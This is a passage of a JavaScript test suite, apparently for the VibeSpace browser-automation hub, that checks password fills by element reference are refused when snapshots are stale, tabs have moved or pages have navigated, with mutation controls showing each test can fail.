    fire(leaseFns, { kind: 'browser-stopped', profileId: T.profileId });
    const afterStop = w4.snapshotSlotOf(T2);
    w4.shutdown();
    const specKeysOk = (sl) => !!(sl && Array.isArray(sl.specs) && sl.specs.length && sl.specs.every((x) => Object.keys(x).sort().join(',') === 'name,nth,ref,role'));
    ok(!!(n4 && n4.ok && sl1 && sl1.keys.join(',') === 'at,epoch,navSeqs,seq,specs,tid,unknown' && specKeysOk(sl1) && sl1.tid === null && Array.isArray(sl1.navSeqs) && sl1.navSeqs.length === 2 && !JSON.stringify(sl1).includes(PW_D) && !/alice|web-login/.test(JSON.stringify(sl1))),
      'B-21cc (r2849 (4)): the slot holds references (ref, role, name, nth — what the note held before) and counts (the epoch, each tab\'s navigations) only: no value, no entry name, no page text beyond the references', sl1);
    ok(!!(sl2 && sl2b && sl2.seq > sl1.seq && sl2.specs[0].ref === '@e9' && sl2b.specs[0].ref === '@e8' && r4 && r4.ok && sl3 && sl3.tid === tidS && sl3.specs === null && sl3.navSeqs === null),
      'B-21cc (r2849 (4)): ONE slot per conversation — a newer note replaces it, another conversation keeps its own; once adopted it keeps only the tab and its number (the counts dropped)', { sl2, sl2b, sl3, r4: r4 && r4.code });
    ok(!!(afterHelper && afterEnd === null && otherStays && afterStop === null), 'B-21cc (r2849 (4)): GONE WITH THE CONVERSATION — its lease\'s end takes its slot (a helper\'s end keeps it; another conversation\'s stays); the browser\'s stop takes every slot', { afterHelper: !!afterHelper, afterEnd, otherStays: !!otherStays, afterStop });
    {
      const keepSrc = anchored(bdD, 'if (ev.browserKey) dropSnapSlots(pid, ev.browserKey); ', '', 'B-21cc control: the slot outlives its conversation');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', keepSrc, 'slot-outlives'));
      await noteNow(w, '@e7');
      fire(leaseFns, { kind: 'detach', browserKey: T.browserKey, profileId: T.profileId });
      const left = w.snapshotSlotOf(T);
      w.shutdown();
      ok(!!left, 'RED CONTROL (r2849 (4)): a slot not dropped at the lease\'s end outlives its conversation — the leg above can go red', { left: !!left });
    }

    // the MOMENT and the SAME DOCUMENT: a mover after the verb's own /resolve instant, or an unknown instant, keeps the tab unknown;
    // an older snapshot is never used once a newer one came (the second reader's same-document case: agent-browser renumbers @eN)
    const w6 = await worldD(Dm);
    cur = { ok: true, targetId: tidS }; resetD();
    await sleepD(3); w6.moveTab('tab-verb', { browserKey: T.browserKey });
    const nLate = await w6.noteSnapshot(T, { parsedRefs: REF('@e5'), since: Date.now() - 1000 }); // the mover came after the verb's /resolve
    const rLate = await fillRef(w6);
    const nZero = await w6.noteSnapshot(T, { parsedRefs: REF('@e5'), since: 0 });
    const rZero = await fillRef(w6);
    resetD();
    await noteNow(w6, '@e2'); const rA = await fillRef(w6, '@e2'); const landedA = valOf(tidS) === PW_D; resetD();
    await w6.noteSnapshot(T, { parsedRefs: REF('@e2', 'Email'), since: 0 }); const rB = await fillRef(w6, '@e2');
    const nothingB = valOf(tidS) === '' && valOf(tidO) === '';
    resetD(); w6.shutdown();
    ok(!!(nLate && nLate.code === 'tab_moved' && refusedMoved(rLate) && nZero && nZero.code === 'tab_moved' && refusedMoved(rZero)), 'B-21cc (r2849): a mover AFTER the snapshot verb\'s own /resolve instant, or no instant at all, keeps the snapshot\'s tab UNKNOWN — a fill by reference refuses by name', { nLate, rLate: rLate && rLate.error, nZero, rZero: rZero && rZero.error });
    ok(!!(rA && rA.ok && landedA && refusedMoved(rB) && nothingB), 'B-21cc (r2849): the SAME DOCUMENT — an older snapshot adopted on the tab is NEVER used once a newer note came whose tab is unknown (agent-browser renumbers @eN): refused by name, nothing filled', { rA: rA && rA.code, rB: rB && rB.error });
    {
      const noMoment = anchored(bdD, '    if (hasSince && (!since || ep.at >= since)) {\n', '    if (hasSince && !since) {\n', 'B-21cc control: the moment not asked');
      const w = await worldD(MD.load('src/server/browser-dialogs.js', noMoment, 'no-moment'));
      cur = { ok: true, targetId: tidS }; resetD();
      await sleepD(3); w.moveTab('tab-verb', { browserKey: T.browserKey });
      await w.noteSnapshot(T, { parsedRefs: REF('@e5'), since: Date.now() - 1000 });
      const r = await fillRef(w); const landed = valOf(tidS) === PW_D;
      resetD(); w.shutdown();
      ok(!!(r && r.ok && landed), 'RED CONTROL (r2849): the moment not asked — a snapshot taken BEFORE a mover is adopted on the tab after it: the moment leg can go red', { r: r && r.code });
      const older = anchored(bdD, "    if (s.unknown) return { ok: false, why: s.unknown === 'blackout' ? '— VibeSpace was not watching this browser when that snapshot was taken' : moved }; // r3159 (3): the true reason\n", '    if (s.unknown) return { ok: true, refs: e.snapshotRefs };\n', 'B-21cc control: the older snapshot used');
      const w7 = await worldD(MD.load('src/server/browser-dialogs.js', older, 'older-snapshot'));
      resetD(); await noteNow(w7, '@e2'); await fillRef(w7, '@e2'); resetD();
      await w7.noteSnapshot(T, { parsedRefs: REF('@e2', 'Email'), since: 0 }); const r7 = await fillRef(w7, '@e2'); const landed7 = valOf(tidS) === PW_D;
      resetD(); w7.shutdown();
      ok(!!(r7 && r7.ok && landed7), 'RED CONTROL (r2849): the older snapshot used — the newer note\'s @e2 (another field) is filled by the OLDER snapshot\'s @e2: the same-document leg can go red', { r7: r7 && r7.code });
    }

    // ── r2992 (round ww38os4bk): THE REFERENCES KEPT HONEST — the wrong field on the right site (the site judgement keeps the value safe) ──
    // (1) A BLACKOUT: a snapshot the watch could not see makes the slot UNKNOWN — never the older snapshot a stash restores on its tab
    const blackout = async (Dmod) => {
      const w = await worldD(Dmod);
      cur = { ok: true, targetId: tidS }; resetD();
      await noteNow(w, '@e2');
      const rA = await fillRef(w, '@e2'); const landedA = valOf(tidS) === PW_D; resetD(); // A adopted on S
      const m0 = fkD.mark();
      fkD.dropSockets(); await sleepD(120);
      const nB = await w.noteSnapshot(T, { parsedRefs: REF('@e2', 'Email'), since: Date.now() }); // B, renumbered, while the watch is down
      await w.arm(T.profileId);
      await waitD(() => fkD.calls().filter((c) => c.seq > m0 && c.method === 'Page.enable').length >= 2); await sleepD(120);
      const rB = await fillRef(w, '@e2');
      const res = { rA: !!(rA && rA.ok), landedA, nB, rB: rB && { ok: rB.ok, code: rB.code, error: rB.error }, landedB: valOf(tidS) === PW_D, nothingB: valOf(tidS) === '' && valOf(tidO) === '' };
      resetD(); w.shutdown();
      return res;
    };
    const bo = await blackout(Dm);
    ok(gateOf(bo.rA) && gateOf(bo.landedA) && gateOf(bo.nB) && bo.nB.code === 'not_watched' && !!(bo.rB && !bo.rB.ok && bo.rB.code === 'target_not_found' && /VibeSpace was not watching this browser when that snapshot was taken/.test(bo.rB.error || '') && /snapshot -i/.test(bo.rB.error || '')) && verdictOf(bo.nothingB), 'B-21cc (r2992 (1), r3159 (3)): A BLACKOUT — a snapshot taken while the watch is not open makes the slot UNKNOWN, so the fill by reference after the watch returns refuses by name with the TRUE reason (VibeSpace was not watching the browser then; take a new snapshot); the OLDER snapshot the stash restored on the tab is never used', bo);
    {
      const boSrc = anchored(bdD, "    if (!w || w.state !== 'open') { if (pid) snapSlots.set(slotKeyOf(pid, target && target.browserKey), { seq: ++snapSeq, at: now(), tid: null, epoch: null, navSeqs: null, specs: null, unknown: 'blackout' }); return { ok: false, count: 0, code: 'not_watched' }; }", "    if (!w || w.state !== 'open') return { ok: false, count: 0 };", 'B-21cc control: a note in a blackout leaves the slot as it was');
      const boR = await blackout(MD.load('src/server/browser-dialogs.js', boSrc, 'blackout-keeps-slot'));
      ok(verdictOf(boR.landedB), 'RED CONTROL (r2992 (1)): a note in a blackout that leaves the slot as it was — the stash restores the OLDER snapshot and the newer @e2 fills the older one\'s field: the leg above can go red', { rB: boR.rB });
    }
    // (2) ONE SLOT PER DRIVER: a helper (its own driver on its own tab) keeps its snapshot under ITS key — the parent never adopts it
    const helperScene = async (Dmod) => {
      const w = await worldD(Dmod);
      cur = { ok: true, targetId: tidS }; resetD();
      const TH = { profileId: T.profileId, browserKey: T.browserKey + '.1' };
      await sleepD(3);
      const nH = await w.noteSnapshot(TH, { parsedRefs: REF('@e5'), since: Date.now() });
      const rP = await fillRef(w, '@e5'); // the PARENT fills by a reference its own driver's snapshot never showed
      const res = { nH, rP: rP && { ok: rP.ok, code: rP.code, error: rP.error }, landed: valOf(tidS) === PW_D, nothing: valOf(tidS) === '' && valOf(tidO) === '', own: w.snapshotSlotOf(TH), parent: w.snapshotSlotOf(T) };
      resetD(); w.shutdown();
      return res;
    };
    const hs = await helperScene(Dm);
    ok(!!(hs.nH && hs.nH.ok && hs.rP && !hs.rP.ok && hs.rP.code === 'target_not_found' && hs.nothing && hs.own && hs.own.specs && hs.own.specs[0].ref === '@e5' && hs.parent && hs.parent.tid === tidS),
      'B-21cc (r2992 (2)): ONE SLOT PER DRIVER — a helper\'s snapshot is kept under the helper\'s own key; the parent\'s fill by that reference never adopts it (refused by name, nothing filled)', { rP: hs.rP, own: hs.own && hs.own.seq, parent: hs.parent && hs.parent.tid });
    {
      const keySrc = anchored(bdD, "const slotKeyOf = (profileId, browserKey) => `${String(profileId || '')}\\0${String(browserKey || '') || '*'}`;", "const slotKeyOf = (profileId, browserKey) => `${String(profileId || '')}\\0${parentKey(browserKey) || '*'}`;", 'B-21cc control: one slot per parent conversation'); // stale-pins: kept — the older line, planted back as this RED control
      const hsR = await helperScene(MD.load('src/server/browser-dialogs.js', keySrc, 'slot-per-parent'));
      ok(verdictOf(hsR.landed), 'RED CONTROL (r2992 (2)): a slot per PARENT — the parent\'s fill adopts the helper\'s snapshot and fills its field: the leg above can go red', { rP: hsR.rP });
    }
    // (3) THE COUNT THE SNAPSHOT RAN UNDER: a page that navigated between the snapshot's /resolve and its note is unknown, never «as after»
    const navScene = async (Dmod) => {
      const w = await worldD(Dmod);
      cur = { ok: true, targetId: tidS };
      const since0 = Date.now(); await sleepD(5);
      fkD.navigate(tidS, SHOP + '?step=2');
      fkD.setDom(tidS, { url: SHOP + '?step=2', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      await sleepD(150);
      const nN = await w.noteSnapshot(T, { parsedRefs: REF('@e5'), since: since0 }); // the snapshot ran BEFORE the navigation, its note came after
      const rN = await fillRef(w, '@e5');
      const res = { nN, rN: rN && { ok: rN.ok, code: rN.code, error: rN.error }, landed: valOf(tidS) === PW_D, nothing: valOf(tidS) === '' && valOf(tidO) === '' };
      fkD.navigate(tidS, SHOP); await sleepD(80); resetD(); w.shutdown();
      return res;
    };
    const ns3 = await navScene(Dm);
    ok(!!(ns3.nN && ns3.nN.ok && ns3.rN && !ns3.rN.ok && ns3.rN.code === 'target_not_found' && /navigated/.test(ns3.rN.error || '') && ns3.nothing),
      'B-21cc (r2992 (3)): THE COUNT THE SNAPSHOT RAN UNDER — a page that navigated at or after the snapshot verb\'s /resolve instant is recorded unknown at the note; the fill there refuses by name (navigated), nothing filled', ns3);
    {
      const navSrc = anchored(bdD, '    for (const x of w.targets.values()) if (inScope(scope, x.targetId) && x.sid) navSeqs.set(x.targetId, hasSince && (Number(x.navAt) || 0) >= since ? -1 : (x.navSeq || 0));', '    for (const x of w.targets.values()) if (inScope(scope, x.targetId) && x.sid) navSeqs.set(x.targetId, x.navSeq || 0);', 'B-21cc control: the count taken at the note'); // stale-pins: kept — the older line, planted back as this RED control
      const nsR = await navScene(MD.load('src/server/browser-dialogs.js', navSrc, 'count-at-note'));
      ok(verdictOf(nsR.landed), 'RED CONTROL (r2992 (3)): the count taken at the NOTE — the old document\'s reference passes on the new document and is filled: the leg above can go red', { rN: nsR.rN });
    }
    // (4) THE MOVES' TWO MAPS PRUNED where the slots are dropped
    const pruneScene = async (Dmod) => {
      const w = await worldD(Dmod);
      w.moveTab('tab-verb', { browserKey: T.browserKey }); w.moveTab('page-born', { profileId: T.profileId });
      const before = w.tabMovesOf();
      fire(leaseFns, { kind: 'detach', browserKey: T.browserKey + '.1', profileId: T.profileId });
      const afterHelper = w.tabMovesOf();
      leasesNow = [];   // the conversation's own lease ends and it holds no other: its entry may go
      fire(leaseFns, { kind: 'detach', browserKey: T.browserKey, profileId: T.profileId });
      const afterEnd = w.tabMovesOf();
      fire(leaseFns, { kind: 'browser-stopped', profileId: T.profileId });
      const afterStop = w.tabMovesOf();
      w.shutdown();
      return { before, afterHelper, afterEnd, afterStop };
    };
    const pr = await pruneScene(Dm);
    ok(gateOf(pr.before.conversations.includes(T.browserKey)) && gateOf(pr.before.browsers.includes(T.profileId)) && gateOf(pr.afterHelper.conversations.includes(T.browserKey)) && !pr.afterEnd.conversations.includes(T.browserKey) && gateOf(pr.afterEnd.browsers.includes(T.profileId)) && verdictOf(pr.afterStop.browsers.includes(T.profileId)),
      'B-21cc (r2992 (4), r3159 (1)): THE MOVES\' MAPS — the conversation\'s entry goes when it holds NO lease on any browser (a helper\'s end keeps it); the browser\'s own mover STAYS at its stop (a stop is a mover a later note is judged against)', pr);
    // row B-b134 (主开发 r15858 (g)): A VERB OF THE HUB'S MOVED ONE SESSION ON ONE BROWSER (the live view's move to the agent's tab) — a helper's
    // own session, or this conversation on another browser, says nothing of the tab the conversation stands on here; its mark goes with its lease
    const driverScene = async (Dmod) => {
      const w = await worldD(Dmod), H = T.browserKey + '.1', act = (profileId, browserKey) => w.moveTab('person-tab-act', { profileId, browserKey, driver: true });
      await sleepD(3); w.moveTab('person-tab-act', { profileId: T.profileId }); await sleepD(3); w.noteActiveTab(T, tidO); await sleepD(3);
      const of = (browserKey) => w.rememberedTabOf({ ...T, browserKey }), before = [of(T.browserKey), of(H)];
      act(T.profileId, H); const byHelper = [of(T.browserKey), of(H)]; act('bp-b21cc-other', T.browserKey); const elsewhere = of(T.browserKey), nameless = w.moveTab('person-tab-act', { browserKey: T.browserKey, driver: true }).ok;
      act(T.profileId, T.browserKey); const here = of(T.browserKey), marks = [w.tabMovesOf().drivers.length];
      for (const browserKey of [H, T.browserKey]) { fire(leaseFns, { kind: 'detach', browserKey, profileId: T.profileId }); marks.push(w.tabMovesOf().drivers.length); }
      act(T.profileId, T.browserKey); act('bp-b21cc-other', T.browserKey); const of2 = () => { const m = w.tabMovesOf(); return [m.drivers.length, m.browsers.includes(T.profileId)]; }, stop = [of2()]; // (r16008 (e)) a conversation's own browser ends by its stop, no lease's end is told
      fire(leaseFns, { kind: 'browser-stopped', profileId: T.profileId }); stop.push(of2());
      w.shutdown();
      return { before, byHelper, elsewhere, nameless, here, marks, stop };
    };
    const dr = await driverScene(Dm);
    ok(dr.before.join() === [tidO, tidO].join() && dr.byHelper[0] === tidO && dr.byHelper[1] === null && dr.elsewhere === tidO && dr.nameless === false && dr.here === null, 'row B-b134: a move of ONE session on ONE browser is that session\'s alone — a helper\'s, or the conversation\'s own on another browser, leaves the hub knowing the tab the conversation stands on here; its own here does not', dr);
    ok(dr.marks.join() === '3,2,1', '…and each mark goes when that session\'s lease on that browser ends', dr.marks);
    ok(dr.stop.length === 2 && dr.stop[0][0] === 2 && dr.stop[1][0] === 1 && dr.stop[1][1] === true, '…or when that browser stops (a conversation\'s own one ends so, and tells no lease\'s end): its marks go, another browser\'s stays, and the browser keeps one mover of its own', dr.stop);
    {
      const drS = await driverScene(MD.load('src/server/browser-dialogs.js', anchored(bdD, 'if (k.startsWith(`${pid}\\0`)) { tabMoves.byDriver.delete(k);', 'if (false) { tabMoves.byDriver.delete(k);', 'row B-b134 control: the marks kept at the stop'), 'driver-kept'));
      ok(drS.stop.length === 2 && drS.stop[1][0] === 2, 'RED CONTROL (dropped by a lease\'s end alone): the mark of a conversation\'s own browser stays for the life of the hub', drS.stop);
    }
    {
      const drR = await driverScene(MD.load('src/server/browser-dialogs.js', anchored(bdD, 'if (driver) tabMoves.byDriver.set(slotKeyOf(pid, browserKey), rec); else if (bk)', 'if (bk)', 'row B-b134 control: the move noted for the conversation'), 'driver-wide'));
      ok(drR.byHelper[0] === null, 'RED CONTROL (noted for the whole conversation): a helper\'s move makes the hub forget its parent\'s tab', drR);
    }
    // r3159 (1a): a conversation that still holds a lease on ANOTHER browser — that other lease's end never forgets ITS mover: a snapshot
    // whose verb was in flight when its own tab act moved the tab stays unknown, never adopted on the moved tab
    const pruneLive = async (Dmod) => {
      const w = await worldD(Dmod);
      cur = { ok: true, targetId: tidS }; resetD();
      leasesNow = [{ profileId: T.profileId, browserKey: T.browserKey }];   // it still holds THIS browser
      const since0 = Date.now(); await sleepD(3);
      w.moveTab('tab-verb', { browserKey: T.browserKey });   // its own tab act moves the tab while the snapshot's verb is in flight
      fire(leaseFns, { kind: 'detach', browserKey: T.browserKey, profileId: 'bp-b21cc-other' });   // the OTHER browser's lease ends
      const n = await w.noteSnapshot(T, { parsedRefs: REF('@e5'), since: since0 });
      const r = await fillRef(w, '@e5');
      const res = { n, r: r && { ok: r.ok, code: r.code, error: r.error }, landed: valOf(tidS) === PW_D, nothing: valOf(tidS) === '' && valOf(tidO) === '', kept: w.tabMovesOf().conversations.includes(T.browserKey) };
      resetD(); w.shutdown(); leasesNow = [];
      return res;
    };
    const pl = await pruneLive(Dm);
    ok(!!(pl.kept && pl.n && pl.n.code === 'tab_moved' && refusedMoved(pl.r) && pl.nothing), 'B-21cc (r3159 (1a)): another browser\'s lease ending keeps the conversation\'s moves entry while it holds a lease here — the snapshot in flight across its own tab act stays UNKNOWN and the fill refuses by name', pl);
    {
      const forgetSrc = anchored(bdD, '      if (parentKey(browserKey) === String(browserKey) && !holdsAnyLease(browserKey)) tabMoves.byConv.delete(String(browserKey));\n', '      if (parentKey(browserKey) === String(browserKey)) tabMoves.byConv.delete(String(browserKey));\n', 'B-21cc control: the prune forgets a live mover'); // stale-pins: kept — r2992's prune, planted back as this RED control
      const plR = await pruneLive(MD.load('src/server/browser-dialogs.js', forgetSrc, 'prune-forgets-mover'));
      ok(verdictOf(plR.landed), 'RED CONTROL (r3159 (1a), r2992\'s prune): the other lease\'s end deletes the conversation\'s whole entry — the note sees no mover since the /resolve and the snapshot is adopted on the MOVED tab: the leg above can go red', plR);
    }
    {
      const keepMoves = anchored(bdD, '      if (parentKey(browserKey) === String(browserKey) && !holdsAnyLease(browserKey)) tabMoves.byConv.delete(String(browserKey));\n', '', 'B-21cc control: the moves never pruned');
      const prR = await pruneScene(MD.load('src/server/browser-dialogs.js', keepMoves, 'moves-unpruned'));
      ok(verdictOf(prR.afterEnd.conversations.includes(T.browserKey)), 'RED CONTROL (r2992 (4)): the conversation\'s entry never pruned — it outlives its lease: the leg above can go red', prR);
    }
    // (5) ONE CLOCK: a mover is stamped on the keeper's clock, the one the route stamps the verb's /resolve instant with — a hub whose
    // dialogs clock lags the keeper's still knows a mover after /resolve; and the remembered tab is judged by NUMBER (no same-ms tie)
    const clockScene = async (Dmod) => {
      const AHEAD = 60000;
      const w = await worldD(Dmod, { clock: () => Date.now() + AHEAD });
      cur = { ok: true, targetId: tidS }; resetD();
      const since = Date.now() + AHEAD; // the verb's /resolve instant, on the keeper's clock
      await sleepD(3); w.moveTab('tab-verb', { browserKey: T.browserKey }); // a mover AFTER it
      const n = await w.noteSnapshot(T, { parsedRefs: REF('@e5'), since });
      const r = await fillRef(w, '@e5');
      const res = { n, r: r && { ok: r.ok, code: r.code, error: r.error }, landed: valOf(tidS) === PW_D, nothing: valOf(tidS) === '' && valOf(tidO) === '' };
      resetD(); w.shutdown();
      return res;
    };
    const cs = await clockScene(Dm);
    ok(!!(cs.n && cs.n.code === 'tab_moved' && refusedMoved(cs.r) && cs.nothing), 'B-21cc (r2992 (5)): ONE CLOCK — a mover after the verb\'s /resolve instant is known as such though the dialogs\' own clock lags the keeper\'s by a minute: the slot is unknown, the fill refuses by name', cs);
    {
      const twoClocks = anchored(bdD, '    const rec = { seq: ++tabMoveSeq, at: clockNow(), why };', '    const rec = { seq: ++tabMoveSeq, at: now(), why };', 'B-21cc control: the mover on the dialogs\' own clock'); // stale-pins: kept — the older line, planted back as this RED control
      const csR = await clockScene(MD.load('src/server/browser-dialogs.js', twoClocks, 'two-clocks'));
      ok(verdictOf(csR.landed), 'RED CONTROL (r2992 (5)): two clocks — the mover stamped on a clock a minute behind the /resolve instant reads as BEFORE it, and the old snapshot is adopted: the leg above can go red', csR);
    }
    {
      // the same-millisecond tie: an ack, then a mover in the SAME millisecond (tried until both land in one) — by number the mover outranks
      const tie = async (Dmod) => {
        const w = await worldD(Dmod);
        let reached = false, got = null;   // r3159 (2): the run says the tie was reached, and the legs require it
        for (let i = 0; i < 40 && !reached; i++) {
          await sleepD(2);
          const t0 = Date.now(); w.noteActiveTab(T, tidO); w.moveTab('person-tab-act', { profileId: T.profileId }); const t1 = Date.now();
          if (t0 === t1) { reached = true; got = w.rememberedTabOf(T); }
        }
        w.shutdown();
        return { reached, got };
      };
      const tieNow = await tie(Dm);
      const tieAt = anchored(bdD, '    return m && m.tid && Number.isInteger(m.moveSeq) && tabEpochOf(pid, target && target.browserKey).seq <= m.moveSeq && tabs.some((x) => x.targetId === m.tid) ? m.tid : null;', '    return m && m.tid && m.at >= tabEpochOf(pid, target && target.browserKey).at && tabs.some((x) => x.targetId === m.tid) ? m.tid : null;', 'B-21cc control: the remembered tab by instants'); // stale-pins: kept — the older line, planted back as this RED control
      const tieOld = await tie(MD.load('src/server/browser-dialogs.js', tieAt, 'remembered-by-instant'));
      ok(gateOf(tieNow.reached) && tieNow.got === null && gateOf(tieOld.reached) && tieOld.got === tidO, 'B-21cc (r2992 (5)): the remembered tab is judged by NUMBER — an ack and a mover in the SAME millisecond: the mover outranks the ack (none named); RED: judged by instants, the tie trusts the ack', { tieNow, tieOld });
    }

    // UNIT 2e's FOLLOW (主开发 r10646 R1, R2) — placed BEFORE (5), which closes the second tab: A PICTURE OF ONE PART READS THE HOLDER's SNAPSHOT BY THE FILL's OWN CONDITIONS, ON THESE
    // REAL DIALOGS — the second law (a ref the holder did not see is refused, never resolved to another element) and the picture READS,
    // never ADOPTS (a person's prepared fill lands after a linked picture)
    {
      // r10717 (1): each read carries THE ASKER's OWN snapshot — the sequence of the note it took (`mine`: the newest one here)
      let mine = null;
      const noteMine = async (w, ref = '@e5', name = 'Password') => { const n = await noteNow(w, ref, name); mine = n && n.seq; return n; };
      const pr = (w, ref, tid, tgt = T, sq = mine) => w.pictureRefFor(tgt, ref, sq)(tid);
      const w7 = await worldD(Dm);
      cur = { ok: true, targetId: tidS };
      resetD(); await noteMine(w7, '@e5');
      const fresh = pr(w7, '@e5', tidS), invented = pr(w7, '@e99', tidS);
      await noteMine(w7, '@e6');
      const older = pr(w7, '@e5', tidS), newer = pr(w7, '@e6', tidS);
      const fl = await fillRef(w7, '@e6');   // the fill adopts the slot on tidS
      const otherTab = pr(w7, '@e6', tidO), ownTab = pr(w7, '@e6', tidS);
      resetD(); await noteMine(w7, '@e5');
      fkD.navigate(tidS, SHOP + '?nav=1'); await sleepD(150);
      const afterNav = pr(w7, '@e5', tidS);
      fkD.navigate(tidS, SHOP); await sleepD(150); resetD();
      await noteMine(w7, '@e5');
      fkD.navigate(tidS, SHOP); await sleepD(150); resetD();   // a reload: the same address again
      const afterReload = pr(w7, '@e5', tidS);
      await noteMine(w7, '@e5');
      await sleepD(3); w7.moveTab('tab-verb', { browserKey: T.browserKey });
      const afterMove = pr(w7, '@e5', tidS);
      await noteMine(w7, '@e5');
      const asked = w7.pictureRefFor(T, '@e5', mine); await sleepD(3); w7.moveTab('tab-verb', { browserKey: T.browserKey });
      const moverBetween = asked(tidS);   // a mover between the door's ask and the road's tab read
      // r10717 (1): TWO SNAPSHOTS SHARE A REF's NUMBER FOR DIFFERENT PARTS (the driver numbers each snapshot anew) — the asker's own, once a
      // newer one replaced the slot, is refused stale by name (never the part the newer one gave that number); the newer one's own
      // sequence reads ITS part; a read with no sequence is stale
      resetD(); const nA = await noteNow(w7, '@e5', 'Password'); const nB = await noteNow(w7, '@e5', 'Search');
      const sharedOld = pr(w7, '@e5', tidS, T, nA && nA.seq), sharedNew = pr(w7, '@e5', tidS, T, nB && nB.seq), noSeq = pr(w7, '@e5', tidS, T, null);
      w7.shutdown();
      const why = (x) => (x && x.ok ? 'OK' : x && x.why);
      const code = (x) => (x && x.ok ? 'OK' : `${x && x.code}: ${String((x && x.error) || '').slice(0, 120)}`);
      const got = { fill: code(fl), freshSpec: fresh && fresh.spec, fresh: why(fresh), invented: why(invented), older: why(older), newer: why(newer), otherTab: why(otherTab), ownTab: why(ownTab), afterNav: why(afterNav), afterReload: why(afterReload), afterMove: why(afterMove), moverBetween: why(moverBetween), sharedOld: why(sharedOld), sharedNew: sharedNew && sharedNew.ok ? sharedNew.spec.name : why(sharedNew), noSeq: why(noSeq) };
      ok(fresh.ok && fresh.spec && fresh.spec.ref === '@e5' && fresh.spec.role === 'textbox' && fresh.spec.name === 'Password' && got.newer === 'OK' && got.ownTab === 'OK' && !!(fl && fl.ok)
        && got.invented === 'no_ref' && got.older === 'no_ref' && got.otherTab === 'stale' && got.afterNav === 'stale' && got.afterReload === 'stale' && got.afterMove === 'stale' && got.moverBetween === 'stale',
        'unit 2e (r10646 R1): THE SECOND LAW on the real dialogs — the holder\'s own newest ref on its own tab is read (its spec); a ref the holder did NOT see is refused, never resolved: one invented, an older snapshot\'s, another tab\'s (the slot adopted on its own), after a navigation, after a reload, after a tab move, and with a mover between the ask and the road\'s tab read', got);
      // RED: the epoch check cut — the ref after a tab move is read as if the holder had seen it
      const NOEPOCH = MD.load('src/server/browser-dialogs.js', anchored(bdD, "        if (s.epoch !== ep0 || ep0 !== ep1) return { ok: false, why: 'stale' };\n", '', 'no epoch'), 'u2e-no-epoch');
      const wr = await worldD(NOEPOCH);
      cur = { ok: true, targetId: tidS };
      resetD(); await noteMine(wr, '@e5');
      await sleepD(3); wr.moveTab('tab-verb', { browserKey: T.browserKey });
      const rMove = pr(wr, '@e5', tidS);
      wr.shutdown();
      ok(!!(rMove && rMove.ok), 'RED (the epoch check cut): the ref of a snapshot taken before a tab move is read as the holder\'s — the leg above reads it', rMove);
      ok(got.sharedOld === 'stale' && got.sharedNew === 'Search' && got.noSeq === 'stale', 'unit 2e (r10717 (1)): THE REF NAMES THE PART THE ASKER\'s OWN SNAPSHOT GAVE — two snapshots on one tab give @e5 to different parts: the first one\'s sequence is refused stale by name once the second replaced the slot (never the second\'s part), the second\'s reads its own part, none carried is stale', { sharedOld: got.sharedOld, sharedNew: got.sharedNew, noSeq: got.noSeq });
      // RED: the sequence check cut — the asker's own @e5 is read as the part the NEWER snapshot gave that number
      const NOSEQ = MD.load('src/server/browser-dialogs.js', anchored(bdD, "      if (String(s.seq) !== String(snap == null ? '' : snap)) return { ok: false, why: 'stale' };   // r10717 (1): the asker's own snapshot, or none\n", '', 'no seq'), 'u2e-no-seq');
      const wq = await worldD(NOSEQ);
      cur = { ok: true, targetId: tidS };
      resetD(); const qA = await noteNow(wq, '@e5', 'Password'); await noteNow(wq, '@e5', 'Search');
      const rq = wq.pictureRefFor(T, '@e5', qA && qA.seq)(tidS);
      wq.shutdown();
      ok(!!(rq && rq.ok && rq.spec && rq.spec.name === 'Search'), 'RED (the sequence check cut): the asker\'s own @e5 (a password field) is read as the part the NEWER snapshot gave that number (a search field) — the leg above reads it', rq);
      // R2: THE PICTURE READS, IT NEVER ADOPTS — a fill prepared on tidS, a peer's picture of another conversation's snapshot there, the fill lands
      const prep = async (Dmod) => {
        const w = await worldD(Dmod);
        cur = { ok: true, targetId: tidS };
        const TP = { profileId: T.profileId, browserKey: 'bk-b21ccpeer' };
        resetD(); await noteNow(w, '@e5');
        const f0 = await fillRef(w, '@e5');   // the person's fill adopts its slot on tidS (prepared)
        resetD();
        await sleepD(3); const nTP = await w.noteSnapshot(TP, { parsedRefs: REF('@e7'), since: Date.now() });
        const peer = pr(w, '@e7', tidS, TP, nTP && nTP.seq);   // the linked holder's picture of one part on the same tab (its own snapshot)
        const f1 = await fillRef(w, '@e5');
        const res = { f0: !!(f0 && f0.ok), f0why: f0 && !f0.ok ? `${f0.code}: ${String(f0.error || '').slice(0, 120)}` : null, peer: why(peer), f1: !!(f1 && f1.ok), f1why: f1 && !f1.ok ? `${f1.code}: ${String(f1.error || '').slice(0, 120)}` : null, landed: valOf(tidS) === PW_D };
        resetD(); w.shutdown();
        return res;
      };
      const r2 = await prep(Dm);
      ok(r2.f0 && r2.peer === 'OK' && r2.f1 && r2.landed, 'unit 2e (r10646 R2): a person\'s fill prepared on a tab, a linked holder\'s picture of one part read on that same tab, the person\'s fill by its ref LANDS as prepared — the picture read the slot and wrote nothing a fill reads', r2);
      const ADOPTS = MD.load('src/server/browser-dialogs.js', anchored(bdD, "      const ep1 = tabEpochOf(pid, bk).seq;\n      const s = snapSlots.get(slotKeyOf(pid, bk));\n", "      const ep1 = tabEpochOf(pid, bk).seq;\n      { const sv0 = snapshotForFill(w, target, e, { ep0, ep1 }); if (sv0.ok && sv0.refs && sv0.refs.specs) { const sp0 = sv0.refs.specs.get(key); if (sp0) return { ok: true, spec: { ref: sp0.ref, role: sp0.role, name: sp0.name, nth: sp0.nth } }; } }\n      const s = snapSlots.get(slotKeyOf(pid, bk));\n", 'adopting reader'), 'u2e-adopts');
      const r2r = await prep(ADOPTS);
      ok(r2r.peer === 'OK' && !r2r.f1 && !r2r.landed, 'RED (a reader that ADOPTS, as 66b90a635 did): the linked picture writes its refs on the tab and the person\'s prepared fill by its ref is refused — the leg above reads it', r2r);
    }
    // (5) THE FRAME NOTE's TAB, WITHOUT A READ: the only tab, or the last ack no mover followed — else none (silent rather than wrong)
    const w5d = await worldD(Dm);
    await sleepD(3); w5d.moveTab('person-tab-act', { profileId: T.profileId }); // the world's own named notes left an ack: a mover after it
    const f0 = w5d.rememberedTabOf(T);
    await sleepD(3); w5d.noteActiveTab(T, tidO); const f1 = w5d.rememberedTabOf(T);
